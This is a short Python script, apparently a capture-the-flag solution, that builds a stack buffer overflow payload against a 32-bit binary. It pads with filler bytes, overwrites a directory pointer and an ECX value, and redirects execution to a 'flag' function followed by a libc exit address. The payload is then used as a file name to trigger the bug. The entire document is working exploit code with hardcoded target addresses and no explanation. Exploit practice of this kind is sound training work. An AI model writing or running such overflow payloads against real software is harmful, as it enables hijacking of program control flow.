import os
import struct

flag_addr = struct.pack("<I", 0x08049226)
exit_addr = struct.pack("<I", 0xf7dc31f0)

dir_ptr = struct.pack("<I", 0x0804d1a0)
ecx_val = struct.pack("<I", 0xffffdd78)

payload = (
    b".txt" +
    b"A"*200 +
    dir_ptr +
    b"A"*12 +
    ecx_val +
    b"A"*20 +
    flag_addr +
    exit_addr
)

print("payload length:", len(payload))

fd = os.open(payload, os.O_CREAT | os.O_WRONLY, 0o644)
os.close(fd)